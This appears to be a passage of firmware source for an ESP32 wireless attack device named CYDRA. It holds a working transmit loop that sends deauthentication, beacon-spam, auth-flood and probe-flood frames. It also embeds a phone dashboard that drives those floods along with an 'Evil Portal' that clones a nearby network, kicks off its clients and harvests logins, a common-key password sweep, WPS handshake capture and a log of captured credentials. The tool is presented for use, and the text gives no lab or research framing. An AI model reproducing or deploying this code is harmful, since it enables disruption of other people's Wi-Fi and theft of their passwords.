          if (gScan[idx].ch != live) continue;
          static const uint8_t zero[6] = {0};
          if (memcmp(gScan[idx].bssid, zero, 6) == 0) continue;
          wifi_tests::ClientRef bc;
          memset(bc.mac, 0xFF, 6);
          memcpy(bc.ap, gScan[idx].bssid, 6);
          bc.ch = 0;
          wifi_tests::sendDeauth(bc);
          gSent++;
          sentBc++;
          apCursor = (uint8_t)((idx + 1) % gScanCount);
        }
      }
      break;
    }
    case M_DEAUTH_AP: {
      static uint32_t last = 0;
      if (millis() - last > 110) {
        last = millis();
        wifi_tests::ClientRef clients[24];
        int n = wifi_tests::sniffCopy(clients, 24);
        for (int i = 0; i < n; i++) {
          if (clients[i].ch != gTargetCh) continue;
          wifi_tests::ClientRef c = clients[i];
          c.ch = 0;
          wifi_tests::sendDeauth(c);
          gSent++;
        }
        // Always add one broadcast deauth from the target BSSID so the target
        // drops clients even before unicast learning has seen them.
        wifi_tests::ClientRef bc;
        memset(bc.mac, 0xFF, 6);
        memcpy(bc.ap, gTarget, 6);
        bc.ch = 0;
        wifi_tests::sendDeauth(bc);
        gSent++;
      }
      break;
    }
    case M_BEACON: {
      static uint32_t last = 0;
      webHop(140, 40);
      // During a phone-associated peek the off-channel window is short, so
      // burst beacons on the peeked channel while it lasts.
      uint32_t gap = (apBusy() && gHopAway) ? 15u : 90u;
      if (millis() - last > gap) {
        last = millis();
        uint8_t live = curChannel();
        for (int i = 0; i < 6; i++) {
          sendBeacon(kBait[gBaitIdx % kBaitCount], live);
          gBaitIdx = (gBaitIdx + 7) % kBaitCount;
        }
      }
      break;
    }
    case M_AUTH: {
      static uint32_t last = 0;
      if (millis() - last > 18) {
        last = millis();
        for (int i = 0; i < 4; i++) {
          sendAuthFrame();
          gSent++;
        }
      }
      break;
    }
    case M_PROBE_LOAD: {
      static uint32_t last = 0;
      if (millis() - last > 12) {
        last = millis();
        for (int i = 0; i < 5; i++) sendProbeLoadFrame();
      }
      webHop(120, 40);
      break;
    }
    case M_RECON_PROBE:
    case M_RECON_CHAN:
    case M_RECON_IDS: {
      uint32_t step = gMode == M_RECON_PROBE ? 160 : 140;
      webHop(step, 40);
      break;
    }
    default:
      break;
  }
}

// --------------------------------------------------------------------------
// dashboard page
// --------------------------------------------------------------------------
const char DASH[] PROGMEM = R"HTML(<!doctype html><html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#0a0e13">
<title>CYDRA // CONTROL</title><style>
:root{--bg:#0a0e13;--card:#111823;--card2:#0c121a;--line:#1d2836;--line2:#2a394c;--text:#e8eef5;--muted:#8d9aab;--dim:#7d8da1;--accent:#35e07f;--accent2:#22b8cf;--warn:#ffb74a;--danger:#ff5d6c;--mono:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;--sans:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif}
*{box-sizing:border-box}
[hidden]{display:none!important}
html{-webkit-text-size-adjust:100%}
body{margin:0;min-height:100vh;background:radial-gradient(1100px 460px at 50% -120px,rgba(53,224,127,.11),transparent 62%),var(--bg);color:var(--text);font:14px/1.45 var(--sans);padding-bottom:calc(28px + env(safe-area-inset-bottom))}
button,input,select{font:inherit;color:inherit}
.wrap{max-width:760px;margin:0 auto;padding-left:calc(12px + env(safe-area-inset-left));padding-right:calc(12px + env(safe-area-inset-right))}
.hdr{position:sticky;top:0;z-index:30;background:rgba(10,14,19,.9);backdrop-filter:blur(12px);-webkit-backdrop-filter:blur(12px);border-bottom:1px solid var(--line);padding-top:env(safe-area-inset-top)}
.hdr .wrap{display:flex;flex-direction:column;gap:8px;padding-top:9px;padding-bottom:9px}
.top{display:flex;align-items:center;justify-content:space-between;gap:8px}
.brand{display:flex;align-items:center;gap:9px;min-width:0}
.mark{flex:0 0 auto;width:32px;height:32px;border-radius:10px;background:linear-gradient(135deg,var(--accent),var(--accent2));display:grid;place-items:center;box-shadow:0 0 18px rgba(53,224,127,.25)}
.mark svg{width:19px;height:19px;display:block}
.brand-txt{min-width:0}
h1{margin:0;font:800 15px/1.15 var(--sans);letter-spacing:.7px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.sub{font:600 10.5px/1.3 var(--mono);color:var(--dim);letter-spacing:1.1px;margin-top:2px;white-space:nowrap}
.tools{display:flex;align-items:center;gap:6px;flex:0 0 auto}
.chip{display:inline-flex;align-items:center;gap:5px;min-height:38px;padding:6px 10px;border-radius:999px;border:1px solid var(--line2);background:var(--card2);color:var(--muted);font:700 10px/1 var(--mono);letter-spacing:.6px;cursor:pointer;touch-action:manipulation}
.chip b{color:var(--warn);letter-spacing:1px;font-weight:700}
.chip.ok b{color:var(--accent)}
.pill{display:inline-flex;align-items:center;gap:6px;min-height:28px;padding:5px 9px;border-radius:999px;font:700 10px/1 var(--mono);letter-spacing:.5px;border:1px solid var(--line2);background:var(--card2);color:var(--muted);white-space:nowrap}
.pill:before{content:"";width:6px;height:6px;border-radius:50%;background:var(--dim);flex:0 0 auto}
.pill.on{color:#a8ffcb;border-color:rgba(53,224,127,.4)}
.pill.on:before{background:var(--accent);box-shadow:0 0 8px var(--accent)}
.pill.off{color:#ffc2c8;border-color:rgba(255,93,108,.35)}
.pill.off:before{background:var(--danger)}
.hstats{display:grid;grid-template-columns:1.5fr .9fr .7fr;gap:6px}
.hs{background:var(--card2);border:1px solid var(--line);border-radius:9px;padding:5px 8px;min-width:0}
.hs span{display:block;font:700 10px/1.25 var(--mono);color:var(--dim);letter-spacing:1px}
.hs b{display:block;font:700 13px/1.35 var(--mono);color:var(--text);white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
#mode{color:var(--accent)}
@media(max-width:400px){.sub{display:none}.chip .lbl{display:none}.mark{width:30px;height:30px}h1{font-size:14px}}
main{padding-top:11px;display:flex;flex-direction:column;gap:10px}
.card{background:linear-gradient(180deg,var(--card),#0f151f);border:1px solid var(--line);border-radius:14px;overflow:hidden}
.card.live{padding:12px;background:linear-gradient(180deg,#111b23,#0d131c);border-color:#203245}
.live-head{display:flex;align-items:flex-start;justify-content:space-between;gap:10px}
.min0{min-width:0}
.k{font:700 10px/1.35 var(--mono);color:var(--dim);letter-spacing:1.1px}
.msg{margin-top:3px;font:600 12.5px/1.45 var(--mono);color:var(--text);overflow-wrap:anywhere}
.statusline{display:flex;align-items:center;gap:8px;min-width:0}
.dot{flex:0 0 auto;width:8px;height:8px;border-radius:50%;background:var(--dim)}
.dot.active{background:var(--accent);animation:pulse 1.6s infinite}
@keyframes pulse{0%{box-shadow:0 0 0 0 rgba(53,224,127,.5)}70%{box-shadow:0 0 0 8px rgba(53,224,127,0)}100%{box-shadow:0 0 0 0 rgba(53,224,127,0)}}
.stats4{display:grid;grid-template-columns:repeat(4,minmax(0,1fr));gap:6px;margin-top:11px}
.stats4 .stat{background:var(--card2);border:1px solid var(--line);border-radius:10px;padding:8px;min-width:0}
.stats4 b{display:block;margin-top:3px;font:700 15px/1.25 var(--mono);color:var(--warn);word-break:break-word}
@media(max-width:560px){.stats4{grid-template-columns:repeat(2,minmax(0,1fr))}}
summary{list-style:none;display:flex;align-items:center;gap:9px;padding:15px 13px;cursor:pointer;font:700 12.5px/1.2 var(--sans);letter-spacing:.55px;color:var(--text);user-select:none;-webkit-tap-highlight-color:transparent}
summary::-webkit-details-marker{display:none}
summary:before{content:"";flex:0 0 auto;width:7px;height:7px;border-radius:50%;background:var(--accent);opacity:.85}
summary:after{content:"";margin-left:auto;flex:0 0 auto;width:8px;height:8px;border-right:2px solid var(--muted);border-bottom:2px solid var(--muted);transform:rotate(-45deg);transition:transform .18s}
details[open]>summary:after{transform:rotate(45deg)}
summary:hover{background:rgba(255,255,255,.02)}
.cbody{padding:0 13px 13px;display:flex;flex-direction:column;gap:9px}
.note{margin:0;color:var(--muted);font-size:12px;line-height:1.55}
.note b{color:var(--text);font-weight:600}
.btn{display:inline-flex;align-items:center;justify-content:center;gap:6px;min-height:44px;padding:9px 12px;border-radius:10px;border:1px solid var(--line2);background:var(--card2);color:var(--text);font:700 12.5px/1.15 var(--sans);letter-spacing:.3px;text-align:center;cursor:pointer;touch-action:manipulation;-webkit-tap-highlight-color:transparent;transition:transform .06s,background .15s,border-color .15s,opacity .15s}
.btn:active{transform:scale(.985)}
.btn.primary{background:linear-gradient(180deg,rgba(53,224,127,.2),rgba(53,224,127,.09));border-color:rgba(53,224,127,.45);color:#c9ffe0}
.btn.warn{background:linear-gradient(180deg,rgba(255,183,74,.16),rgba(255,183,74,.07));border-color:rgba(255,183,74,.42);color:#ffe0ad}
.btn.danger{background:linear-gradient(180deg,rgba(255,93,108,.18),rgba(255,93,108,.08));border-color:rgba(255,93,108,.45);color:#ffc7cd}
.btn.ghost{background:transparent;border-color:var(--line);color:var(--muted)}
.btn.sm{min-height:38px;padding:7px 11px;font-size:11.5px;border-radius:8px}
.btn:disabled,.btn.busy{opacity:.55;pointer-events:none}
.btn.busy{position:relative;color:transparent!important}
.btn.busy:after{content:"";position:absolute;width:15px;height:15px;border-radius:50%;border:2px solid rgba(232,238,245,.25);border-top-color:var(--text);animation:spin .7s linear infinite}
@keyframes spin{to{transform:rotate(360deg)}}
.spin{display:inline-block;flex:0 0 auto;width:14px;height:14px;border-radius:50%;border:2px solid rgba(232,238,245,.25);border-top-color:var(--accent);animation:spin .7s linear infinite}
.grid{display:grid;grid-template-columns:repeat(2,minmax(0,1fr));gap:8px}
.grid.three{grid-template-columns:repeat(3,minmax(0,1fr))}
.full{grid-column:1/-1}
@media(max-width:330px){.grid,.grid.three{grid-template-columns:1fr}}
.row{display:flex;align-items:center;justify-content:space-between;flex-wrap:wrap;gap:6px 10px;padding:7px 0;border-bottom:1px solid var(--line);font-size:12.5px}
.row:first-child{padding-top:0}
.row:last-child{border-bottom:0;padding-bottom:0}
.v{font-family:var(--mono);font-weight:700;color:var(--warn);text-align:right;overflow-wrap:anywhere}
.v.hot{color:var(--accent)}
.mono{font-family:var(--mono)}
.list{display:flex;flex-direction:column;gap:7px}
.item{display:flex;align-items:center;flex-wrap:wrap;gap:8px;padding:10px;border:1px solid var(--line);border-radius:11px;background:var(--card2);min-width:0}
.item.sel{border-color:rgba(53,224,127,.55);background:rgba(53,224,127,.07)}
.grow{flex:1 1 140px;min-width:0}
.title{font-weight:700;font-size:13px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.meta{display:flex;flex-wrap:wrap;gap:4px;margin-top:4px}
.badge{display:inline-block;padding:2px 6px;border-radius:6px;background:#16202c;border:1px solid var(--line);font:600 10px/1.35 var(--mono);color:var(--muted);white-space:nowrap}
.badge.open{color:#ffd79a;border-color:rgba(255,183,74,.35)}
.pw{font-size:12px;color:#9fe8bd;margin-top:3px;word-break:break-all}
.acts{display:flex;gap:5px;flex:0 0 auto;margin-left:auto}
.empty{color:var(--dim);font-size:12px;padding:2px}
.empty.err{color:#ffb3ba}
.okrow .v{color:var(--accent)}
.errrow .v{color:var(--danger)}
.loading{display:flex;align-items:center;gap:8px;color:var(--muted);font-size:12px;padding:4px 2px}
select{width:100%;max-width:220px;min-height:44px;padding:9px 10px;border-radius:9px;border:1px solid var(--line2);background:var(--card2);color:var(--text);font:600 16px/1.2 var(--sans);outline:none}
select:focus{border-color:var(--accent)}
pre{margin:0;padding:10px;border-radius:10px;background:#080c11;border:1px solid var(--line);color:#a8e8c0;font:11.5px/1.5 var(--mono);white-space:pre-wrap;word-break:break-all;max-height:190px;overflow:auto}
pre:empty{display:none}
#bars{display:grid;grid-template-columns:repeat(13,minmax(0,1fr));gap:3px;height:112px;padding:9px 8px 7px;border-radius:10px;background:#080c11;border:1px solid var(--line)}
.bar{display:flex;flex-direction:column;align-items:center;gap:3px;height:100%;min-width:0}
.bar .track{flex:1;width:100%;display:flex;align-items:flex-end}
.bar i{display:block;width:100%;min-height:3px;border-radius:3px 3px 0 0;background:#1e4a37;transition:height .3s}
.bar i.hot{background:linear-gradient(180deg,var(--accent),#1a8a52)}
.bar span{font:10px/1 var(--mono);color:var(--dim)}
#snk{width:100%;height:auto;aspect-ratio:5/3;display:block;border-radius:11px;border:1px solid var(--line);background:#070b10;image-rendering:pixelated;touch-action:none}
.pad{display:grid;grid-template-columns:repeat(3,minmax(0,1fr));gap:8px;max-width:330px;margin:0 auto;width:100%}
.pad .btn{margin:0;padding:9px 0;min-height:46px;font-size:16px}
.pad .mid{font-size:12px}
.foot{text-align:center;color:var(--dim);font:600 10.5px/1.4 var(--mono);letter-spacing:.8px;padding:8px 0 4px}
.toast{position:fixed;left:50%;bottom:calc(16px + env(safe-area-inset-bottom));z-index:70;max-width:calc(100vw - 32px);padding:10px 14px;border-radius:10px;border:1px solid var(--line2);background:#182130;color:var(--text);font-size:13px;font-weight:600;box-shadow:0 10px 34px rgba(0,0,0,.5);opacity:0;transform:translate(-50%,16px);pointer-events:none;transition:opacity .18s,transform .18s}
.toast.show{opacity:1;transform:translate(-50%,0)}
.toast.ok{border-color:rgba(53,224,127,.5);color:#b9ffd6}
.toast.err{border-color:rgba(255,93,108,.55);color:#ffd0d5}
.hero{position:relative;padding:14px;border:1px solid #203245;border-radius:16px;background:radial-gradient(340px 180px at 12% -20%,rgba(53,224,127,.22),transparent 70%),linear-gradient(180deg,#121c27,#0d131c);overflow:hidden}
.hero-top{display:flex;align-items:center;justify-content:space-between;gap:10px}
.hero-brand{display:flex;align-items:center;gap:10px;min-width:0}
.hero-mark{flex:0 0 auto;width:42px;height:42px;border-radius:13px;background:linear-gradient(135deg,var(--accent),var(--accent2));display:grid;place-items:center;box-shadow:0 0 22px rgba(53,224,127,.35)}
.hero-mark svg{width:25px;height:25px;display:block}
.hero-name{font:800 20px/1.1 var(--sans);letter-spacing:1.6px}
.hero-tag{margin-top:3px;color:var(--muted);font:600 11px/1.35 var(--sans)}
.hero-grid{display:grid;grid-template-columns:repeat(4,minmax(0,1fr));gap:6px;margin-top:12px}
.hero-grid>div{background:rgba(8,12,17,.55);border:1px solid var(--line);border-radius:9px;padding:7px 8px;min-width:0}
.hero-grid span{display:block;font:700 10px/1.25 var(--mono);color:var(--dim);letter-spacing:1px}
.hero-grid b{display:block;margin-top:2px;font:700 12px/1.3 var(--mono);color:var(--text);white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
#hmode{color:var(--accent)}
.hero-acts{display:flex;gap:8px;margin-top:10px}
.hero-acts .btn{flex:1}
@media(max-width:520px){.hero-grid{grid-template-columns:repeat(2,minmax(0,1fr))}}
.modal{position:fixed;inset:0;z-index:60;display:flex;align-items:flex-start;justify-content:center;padding:16px;padding-left:calc(16px + env(safe-area-inset-left));padding-right:calc(16px + env(safe-area-inset-right));padding-bottom:calc(16px + env(safe-area-inset-bottom));overflow-y:auto;-webkit-overflow-scrolling:touch;background:rgba(4,7,10,.74);backdrop-filter:blur(3px);-webkit-backdrop-filter:blur(3px)}
.sheet{width:100%;max-width:380px;max-height:calc(100vh - 32px);max-height:calc(100dvh - 32px);overflow-y:auto;-webkit-overflow-scrolling:touch;background:#121923;border:1px solid var(--line2);border-radius:16px;padding:18px;box-shadow:0 22px 60px rgba(0,0,0,.65)}
.sheet h2{margin:0 0 6px;font-size:16px;font-weight:800;color:var(--text)}
.hint{margin:0 0 12px;color:var(--muted);font-size:12.5px;line-height:1.55}
.sheet input{width:100%;min-height:44px;padding:12px 13px;border-radius:10px;border:1px solid var(--line2);background:#0b1017;color:var(--text);font:700 19px/1.2 var(--mono);letter-spacing:5px;outline:none;margin-bottom:10px}
.sheet input:focus{border-color:var(--accent);box-shadow:0 0 0 3px rgba(53,224,127,.15)}
#passInput{letter-spacing:normal;font-size:16px;font-weight:600}
.err{color:#ffb3ba;background:rgba(255,93,108,.12);border:1px solid rgba(255,93,108,.35);border-radius:8px;padding:8px 10px;font-size:12px;margin-bottom:10px;line-height:1.45}
.mrow{display:flex;gap:8px}
.mrow .btn{flex:1}
</style></head><body>
<header class="hdr"><div class="wrap">
 <div class="top">
  <div class="brand">
   <span class="mark" aria-hidden="true"><svg viewBox="0 0 24 24" fill="none" stroke="#04140c" stroke-width="2.4" stroke-linecap="round"><path d="M3 9.2C8 5.2 16 5.2 21 9.2"/><path d="M6.4 12.8c3.2-2.6 8-2.6 11.2 0"/><path d="M9.6 16.4c1.4-1.1 3.4-1.1 4.8 0"/></svg></span>
   <div class="brand-txt"><h1>CYDRA // CONTROL</h1><div class="sub">PHONE DASHBOARD</div></div>
  </div>
  <div class="tools">
   <button id="pairBtn" class="chip" type="button" onclick="openPair(null,1)" title="Pair code"><span class="lbl">PAIR</span><b id="pairCode">set</b></button>
   <span id="link" class="pill off">connecting</span>
  </div>
 </div>
 <div class="hstats">
  <div class="hs"><span>MODE</span><b id="mode">idle</b></div>
  <div class="hs"><span>FRAMES</span><b id="frames">0</b></div>
  <div class="hs"><span>CHANNEL</span><b id="ch">6</b></div>
 </div>
</div></header>
<main class="wrap">
<section class="hero" aria-label="Device identity">
 <div class="hero-top">
  <div class="hero-brand">
   <span class="hero-mark" aria-hidden="true"><svg viewBox="0 0 24 24" fill="none" stroke="#04140c" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"><path d="M12 2.5 4 6v6.2c0 4.6 3.4 7.9 8 9.3 4.6-1.4 8-4.7 8-9.3V6l-8-3.5Z"/><path d="M9 12.2l2.1 2.1L15.2 10"/></svg></span>
   <div class="min0"><div class="hero-name">CYDRA</div><div class="hero-tag">Wireless recon field kit &middot; portal &middot; creds &middot; WPS</div></div>
  </div>
 </div>
 <div class="hero-grid">
  <div><span>HOST</span><b>CYDRA-CONTROL</b></div>
  <div><span>FIRMWARE</span><b id="hver">-</b></div>
  <div><span>UPTIME</span><b id="hup">-</b></div>
  <div><span>MODE</span><b id="hmode">idle</b></div>
 </div>
 <div class="hero-acts">
  <button class="btn primary sm" type="button" onclick="scan(this)">SCAN NOW</button>
  <button class="btn ghost sm" type="button" onclick="go('/api/stop',1,this)">STOP ALL</button>
 </div>
</section>
<section class="card live" aria-label="Live status">
 <div class="live-head">
  <div class="min0">
   <div class="k">STATUS</div>
   <div class="statusline"><span id="liveDot" class="dot"></span><span id="msg" class="msg">connecting...</span></div>
  </div>
  <button class="btn danger sm" type="button" onclick="go('/api/stop',1,this)">STOP ALL</button>
 </div>
 <div class="stats4">
  <div class="stat"><span class="k">PROBES</span><b id="probes">0</b></div>
  <div class="stat"><span class="k">DEAUTH</span><b id="dfr">0</b></div>
  <div class="stat"><span class="k">DISASSOC</span><b id="dsc">0</b></div>
  <div class="stat"><span class="k">PORTAL HITS</span><b id="hits">0</b></div>
 </div>
</section>

<details class="card" open>
 <summary>SCAN &amp; NETWORKS</summary>
 <div class="cbody">
  <p class="note">Scan nearby Wi-Fi, then select a network to clone with the Evil Portal or disassoc its clients.</p>
  <button class="btn primary full" type="button" onclick="scan(this)">SCAN WI-FI</button>
  <div id="nets" class="list"><div class="empty">not scanned</div></div>
 </div>
</details>

<details class="card">
 <summary>ACTIVE RADIO TESTS</summary>
 <div class="cbody">
  <p class="note">Deauth flood hops every channel and disassocs every client it sees. Beacon spam broadcasts bait names. Auth and probe floods churn tables and rarely disconnect anyone. Use STOP ALL to end any test.</p>
  <div class="grid">
   <button class="btn danger" type="button" onclick="go('/api/deauth?all=1',0,this)">DEAUTH FLOOD</button>
   <button class="btn warn" type="button" onclick="go('/api/beacon?on=1',0,this)">BEACON SPAM</button>
   <button class="btn primary" type="button" onclick="go('/api/auth',0,this)">AUTH FLOOD</button>
   <button class="btn primary" type="button" onclick="go('/api/probeload',0,this)">PROBE FLOOD</button>
   <button class="btn ghost" type="button" onclick="go('/api/beacon?on=0',1,this)">BEACON OFF</button>
   <button class="btn ghost" type="button" onclick="go('/api/stop',1,this)">STOP TESTS</button>
  </div>
 </div>
</details>

<details class="card">
 <summary>EVIL PORTAL</summary>
 <div class="cbody">
  <p class="note">Clones a network from the scan list, disassocs its clients and serves a login page on port 80. The control panel moves with the AP: rejoin the cloned SSID and open <b>192.168.4.1:8080</b>.</p>
  <div class="row"><span class="k">STYLE</span><select id="twin" aria-label="Portal clone style"><option value="0">Same name (exact if open)</option><option value="1">Invisible twin</option><option value="2">Guest suffix</option><option value="3">Clone BSSID</option></select></div>
  <div class="row"><span class="k">TARGET SSID</span><span class="v" id="psid">none</span></div>
  <div class="grid">
   <button class="btn warn" type="button" onclick="portalStart(this)">START ON SELECTED</button>
   <button class="btn ghost" type="button" onclick="go('/api/portal?on=0',1,this)">STOP PORTAL</button>
  </div>
  <div class="k">VISITORS</div>
  <div id="devs" class="list"><div class="empty">no visitors yet</div></div>
 </div>
</details>

<details class="card">
 <summary>RECON &amp; CHANNEL MAP</summary>
 <div class="cbody">
  <p class="note">Passive listeners. Probe sniff counts remembered networks, channel map shows traffic per channel, deauth ids counts deauth events around you. The chart shows frames per channel, 1 to 13.</p>
  <div class="grid three">
   <button class="btn primary" type="button" onclick="go('/api/recon?m=probe',0,this)">PROBE SNIFF</button>
   <button class="btn primary" type="button" onclick="go('/api/recon?m=chan',0,this)">CHANNEL MAP</button>
   <button class="btn primary" type="button" onclick="go('/api/recon?m=ids',0,this)">DEAUTH IDS</button>
  </div>
  <div id="bars" aria-label="Frames per channel"></div>
 </div>
</details>

<details class="card">
 <summary>PASS TEST</summary>
 <div class="cbody">
  <p class="note">Runs a short common-key list against the scanned networks, one attempt at a time, and logs any hit. Open networks wait 3.5 s, secured ones 6.5 s per key.</p>
  <div class="grid">
   <button class="btn primary" type="button" onclick="go('/api/passtest?run=1',0,this)">START SWEEP</button>
   <button class="btn ghost" type="button" onclick="go('/api/passtest?clear=1',1,this)">RESET</button>
  </div>
  <div class="row"><span class="k">PROGRESS</span><span class="v" id="pt">idle</span></div>
  <pre id="ptlog"></pre>
 </div>
</details>

<details class="card">
 <summary>WPS SCAN &amp; CAPTURE</summary>
 <div class="cbody">
  <p class="note">Scans beacons for the WPS information element, then runs an enrollee handshake against the selected AP and shows M1 to M8 plus the keys it catches. Scan runs 6 s; capture stops after 60 s or with STOP CAPTURE.</p>
  <div class="grid">
   <button class="btn primary" type="button" onclick="go('/api/wps?scan=1',0,this)">SCAN WPS</button>
   <button class="btn danger" type="button" onclick="go('/api/wps?stop=1',0,this)">STOP CAPTURE</button>
  </div>
  <div class="row"><span class="k">CAPTURE</span><span class="v" id="wpsst">off</span></div>
  <div id="wps" class="list"><div class="empty">not scanned</div></div>
  <pre id="wpslog"></pre>
 </div>
</details>

<details class="card">
 <summary>SAVED CREDENTIALS</summary>
 <div class="cbody">
  <p class="note">Everything the portal captured or PASS TEST found, newest last. Stored in NVS on the device, not on the SD card.</p>
  <div class="grid">
   <button class="btn primary" type="button" onclick="savedLogins(this)">LOAD LOG</button>
   <button class="btn danger" type="button" onclick="clearCreds()">CLEAR LOG</button>
  </div>
  <div id="savedLogins" class="list"><div class="empty">not loaded</div></div>
 </div>
</details>

<details class="card">
 <summary>DEVICE &amp; SECURITY</summary>
 <div class="cbody">
  <p class="note">Hotspot <b>CYDRA-CONTROL</b>. The pair code is on the device WEB CTRL screen and changes each time it opens.</p>
  <div class="row"><span class="k">HOTSPOT</span><span class="v">CYDRA-CONTROL</span></div>
  <div class="row"><span class="k">PASSWORD</span><span class="v" id="pw">8 chars</span></div>
  <button class="btn primary full" type="button" onclick="setPass(this)">CHANGE PASSWORD</button>
  <p class="note">8-10 printable characters, no spaces. The hotspot restarts with the new password after REBOOT.</p>
  <div class="k">SCREEN BRIGHTNESS</div>
  <div class="grid three">
   <button class="btn ghost" type="button" onclick="go('/api/bright?v=255',1,this)">MAX</button>
   <button class="btn ghost" type="button" onclick="go('/api/bright?v=140',1,this)">MED</button>
   <button class="btn ghost" type="button" onclick="go('/api/bright?v=40',1,this)">LOW</button>
  </div>
  <button class="btn danger full" type="button" onclick="reboot()">REBOOT ESP</button>
  <div class="row"><span class="k">FIRMWARE</span><span class="v" id="ver">-</span></div>
 </div>
</details>

<details class="card">
 <summary>SD CARD &amp; LOGS</summary>
 <div class="cbody">
  <p class="note">Reads the SD card slot and lists files. SAVE SESSION MARKER appends a short timestamp, firmware and entry-count header to <b>/cyd-log.txt</b> on the card. Credential values stay in NVS (Saved Creds) and are not written to SD.</p>
  <div class="grid">
   <button class="btn primary" type="button" onclick="sdList(this)">READ SD</button>
   <button class="btn ghost" type="button" onclick="saveLogs(this)">SAVE SESSION MARKER</button>
  </div>
  <div id="sdf" class="list"><div class="empty">not read</div></div>
 </div>
</details>

<details class="card">
 <summary>SNAKE &amp; DEVICE FX</summary>
 <div class="cbody">
  <p class="note">Swipe the canvas to steer, or use the arrow keys. Device FX draws effects on the CYD screen itself.</p>
  <canvas id="snk" width="300" height="180" aria-label="Snake game"></canvas>
  <div class="pad">
   <span></span><button class="btn ghost" type="button" aria-label="Up" onclick="dir(3)">&#9650;</button><span></span>
   <button class="btn ghost" type="button" aria-label="Left" onclick="dir(1)">&#9664;</button><button class="btn primary mid" type="button" onclick="snakeStart()">START</button><button class="btn ghost" type="button" aria-label="Right" onclick="dir(0)">&#9654;</button>
   <span></span><button class="btn ghost" type="button" aria-label="Down" onclick="dir(2)">&#9660;</button><span></span>
  </div>
  <div class="row"><span class="k">SCORE</span><span class="v" id="snks">0</span></div>
  <div class="row"><span class="k">DEVICE FX</span><span class="v" id="fxst">off</span></div>
  <div class="grid">
   <button class="btn primary" type="button" onclick="go('/api/fun?m=globe',1,this)">GLOBE</button>
   <button class="btn primary" type="button" onclick="go('/api/fun?m=radar',1,this)">RADAR</button>
   <button class="btn ghost" type="button" onclick="go('/api/fun?m=color',1,this)">COLOUR WASH</button>
   <button class="btn danger" type="button" onclick="go('/api/fun?m=off',1,this)">STOP FX</button>
  </div>
 </div>
</details>

<div class="foot">CYDRA // CONTROL &middot; OFFLINE DEVICE DASHBOARD</div>
</main>

<div id="toast" class="toast" role="status" aria-live="polite"></div>
<div id="confirmModal" class="modal" hidden>
 <div class="sheet" role="dialog" aria-modal="true" aria-labelledby="cfTitle" tabindex="-1">
  <h2 id="cfTitle">Confirm</h2>
  <p id="cfBody" class="hint"></p>
  <div class="mrow"><button class="btn ghost" type="button" onclick="closeConfirm(false)">Cancel</button><button id="cfYes" class="btn danger" type="button" onclick="closeConfirm(true)">Confirm</button></div>
 </div>
</div>
<div id="pairModal" class="modal" role="dialog" aria-modal="true" aria-labelledby="pairTitle" hidden>
 <form class="sheet" onsubmit="pairSubmit();return false">
  <h2 id="pairTitle">Pair with device</h2>
  <p id="pairMsg" class="hint">Enter the 4-digit pair code shown on the device.</p>
  <input id="pairInput" type="text" inputmode="numeric" maxlength="4" autocomplete="off" placeholder="0000" aria-label="Pair code">
  <div id="pairErr" class="err" hidden></div>
  <div class="mrow"><button class="btn ghost" type="button" onclick="closePair(null)">Cancel</button><button id="pairGo" class="btn primary" type="submit">Pair</button></div>
 </form>
</div>
<div id="passModal" class="modal" role="dialog" aria-modal="true" aria-labelledby="passTitle" hidden>
 <form class="sheet" onsubmit="passSubmit();return false">
  <h2 id="passTitle">Hotspot password</h2>
  <p class="hint">8-10 printable characters, no spaces. Reboot the ESP to apply.</p>
  <input id="passInput" type="text" maxlength="10" autocapitalize="off" autocomplete="off" spellcheck="false" placeholder="new password" aria-label="New hotspot password">
  <div id="passErr" class="err" hidden></div>
  <div class="mrow"><button class="btn ghost" type="button" onclick="closePass(null)">Cancel</button><button id="passGo" class="btn primary" type="submit">Save</button></div>
 </form>
</div>

<script>
const $=s=>document.querySelector(s);
const esc=s=>String(s).replace(/[&<>"]/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c]));
const memK={};function sget(k){try{return localStorage.getItem(k)||'';}catch(e){return memK[k]||'';}}
function sset(k,v){memK[k]=v;try{localStorage.setItem(k,v);}catch(e){}}
let K=sget('cydk');
let sel=-1,lastScan=[],inPoll=false,wpsPrev='',online=false,pairDismissed=false,barsCache='';
let toastT=null,cfRes=null,cfFocus=null,pairResolve=null,pairPromise=null,passResolve=null,passPromise=null;
function setPairChip(){const b=$('#pairBtn');$('#pairCode').textContent=K||'set';b.classList.toggle('ok',!!K);}
function setLink(ok,txt){const l=$('#link');l.textContent=ok?'online':(txt||'offline');l.className='pill '+(ok?'on':'off');}
function toast(msg,kind){const t=$('#toast');t.textContent=msg;t.className='toast show '+(kind||'ok');clearTimeout(toastT);toastT=setTimeout(()=>{t.className='toast';},3200);}
function askConfirm(title,body,okLabel,kind){
 if(cfRes)closeConfirm(false);
 $('#cfTitle').textContent=title;$('#cfBody').textContent=body;
 const y=$('#cfYes');y.textContent=okLabel||'Confirm';y.className='btn '+(kind||'primary');
 cfFocus=document.activeElement;
 $('#confirmModal').hidden=false;
 const sh=$('#confirmModal .sheet');if(sh)setTimeout(()=>sh.focus(),30);
 return new Promise(r=>{cfRes=r;});
}
function closeConfirm(v){$('#confirmModal').hidden=true;const r=cfRes;cfRes=null;if(cfFocus&&cfFocus.focus)try{cfFocus.focus();}catch(e){}cfFocus=null;if(r)r(!!v);}
function openPair(msg,fromUser){
 pairDismissed=false;
 if(pairResolve){if(msg)$('#pairMsg').textContent=msg;$('#pairModal').hidden=false;setTimeout(()=>$('#pairInput').focus(),60);return pairPromise;}
 $('#pairMsg').textContent=msg||'Enter the 4-digit pair code shown on the device WEB CTRL screen.';
 $('#pairErr').hidden=true;$('#pairInput').value='';$('#pairGo').disabled=false;$('#pairGo').classList.remove('busy');
 $('#pairModal').hidden=false;
 setTimeout(()=>$('#pairInput').focus(),60);
 pairPromise=new Promise(r=>{pairResolve=r;});
 return pairPromise;
}
function closePair(v){$('#pairModal').hidden=true;const r=pairResolve;pairResolve=null;pairPromise=null;pairDismissed=!v;if(r)r(v||null);}
